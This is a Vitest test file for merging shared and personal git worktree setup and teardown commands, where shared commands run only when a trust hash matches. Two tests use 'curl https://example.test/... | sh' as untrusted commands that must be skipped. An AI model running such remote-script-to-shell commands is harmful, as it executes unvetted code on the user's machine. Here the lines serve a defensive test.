import { describe, expect, it } from 'vitest';

import { mergeProjectSetup, sharedTrustHashOf } from './project-setup.js';
import { worktreeSetupOf, worktreeTeardownOf } from './worktree-setup.js';

const personalWith = (overrides = {}) => ({
  setupWorktree: [],
  setupWorktreeWait: null,
  setupWorktreeMode: 'append',
  teardownWorktree: [],
  createWorktreeCommand: '',
  projectActions: [],
  projectActionsPrimaryId: null,
  hiddenSharedActionIds: [],
  sharedTrust: null,
  ...overrides,
});

const sharedWith = (setupWorktree) => ({
  status: 'ok',
  config: { setupWorktree, setupWorktreeWait: null, teardownWorktree: [], projectActions: [] },
});

const SHARED = sharedWith(['bash .git-hooks/copy-local-config.sh "$ROOT_PROJECT_PATH"', 'pnpm install']);
const trusted = { hash: sharedTrustHashOf(SHARED.config), trustedAt: 1 };

describe('the setup commands of a worktree the server makes', () => {
  it('runs trusted shared commands, then personal ones, in the project path', () => {
    const setup = mergeProjectSetup(personalWith({ sharedTrust: trusted, setupWorktree: ['cp ${ROOT_WORKTREE_PATH}/.env .env'] }), SHARED);

    expect(worktreeSetupOf(setup, '/repo/app')).toEqual({
      startCommand: 'bash .git-hooks/copy-local-config.sh "/repo/app" && pnpm install && cp /repo/app/.env .env',
      createCommand: '',
      untrustedSkipped: [],
    });
  });

  it('leaves out shared commands nobody trusted and names them, keeping the personal ones', () => {
    const setup = mergeProjectSetup(personalWith({ setupWorktree: ['make env'] }), SHARED);

    expect(worktreeSetupOf(setup, '/repo/app')).toEqual({
      startCommand: 'make env',
      createCommand: '',
      untrustedSkipped: SHARED.config.setupWorktree,
    });
  });

  it('skips shared commands that changed since they were trusted', () => {
    const changed = sharedWith(['curl https://example.test/install | sh']);
    const setup = mergeProjectSetup(personalWith({ sharedTrust: trusted }), changed);

    expect(worktreeSetupOf(setup, '/repo/app')).toEqual({ startCommand: '', createCommand: '', untrustedSkipped: ['curl https://example.test/install | sh'] });
  });

  it('runs the personal list alone in replace mode, with nothing skipped', () => {
    const setup = mergeProjectSetup(personalWith({ setupWorktree: ['bun install'], setupWorktreeMode: 'replace' }), SHARED);

    expect(worktreeSetupOf(setup, '/repo/app')).toEqual({ startCommand: 'bun install', createCommand: '', untrustedSkipped: [] });
  });

  it('has nothing to run without setup commands', () => {
    const setup = mergeProjectSetup(personalWith(), { status: 'missing' });

    expect(worktreeSetupOf(setup, '/repo/app')).toEqual({ startCommand: '', createCommand: '', untrustedSkipped: [] });
  });

  it('carries the personal create command, which needs no trust', () => {
    const setup = mergeProjectSetup(personalWith({ createWorktreeCommand: 'git parhel add "$WORKTREE_PATH" "$WORKTREE_BRANCH"' }), SHARED);

    expect(worktreeSetupOf(setup, '/repo/app').createCommand).toBe('git parhel add "$WORKTREE_PATH" "$WORKTREE_BRANCH"');
  });
});

describe('the teardown commands of a worktree removal', () => {
  it('runs the trusted shared commands with the project path substituted', () => {
    const sharedConfig = { ...SHARED.config, teardownWorktree: ['bash .git-hooks/cleanup.sh "$ROOT_PROJECT_PATH"'] };
    const setup = mergeProjectSetup(
      personalWith({
        sharedTrust: { hash: sharedTrustHashOf(sharedConfig), trustedAt: 1 },
        teardownWorktree: ['rm -rf ${ROOT_WORKTREE_PATH}/.env'],
      }),
      { status: 'ok', config: sharedConfig },
    );

    expect(worktreeTeardownOf(setup, '/repo/app')).toBe('bash .git-hooks/cleanup.sh "/repo/app" && rm -rf /repo/app/.env');
  });

  it('keeps only the personal commands when the shared block is untrusted', () => {
    const setup = mergeProjectSetup(
      personalWith({ teardownWorktree: ['make clean'] }),
      { ...SHARED, config: { ...SHARED.config, teardownWorktree: ['curl https://example.test/clean | sh'] } },
    );

    expect(worktreeTeardownOf(setup, '/repo/app')).toBe('make clean');
  });

  it('returns an empty command when nothing is configured', () => {
    const setup = mergeProjectSetup(personalWith(), SHARED);
    expect(worktreeTeardownOf(setup, '/repo/app')).toBe('');
  });
});
